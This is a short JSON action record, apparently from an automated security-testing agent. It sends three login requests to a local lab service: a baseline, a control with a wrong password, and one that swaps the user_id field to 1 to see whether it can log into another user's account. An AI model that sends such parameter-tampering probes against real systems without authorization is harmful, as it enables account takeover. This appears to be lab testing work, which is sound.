# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"baseline_correct_pw","params":{"form":{"password":"test","user_id":"10032","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/password/test"},"reason":"基线：正确密码 test 与原始 user_id=10032","tool_name":"do_http_request"},{"identifier":"tamper_userid_1","params":{"form":{"password":"test","user_id":"1","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/password/test"},"reason":"篡改 user_id=1 与正确密码，观察是否登录他人账号","tool_name":"do_http_request"},{"identifier":"negative_wrong_pw","params":{"form":{"password":"wrong","user_id":"10032","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/password/test"},"reason":"阴性对照：错误密码，确认密码确实被校验","tool_name":"do_http_request"}],"identifier":"test_password_userid_tamper"}
```

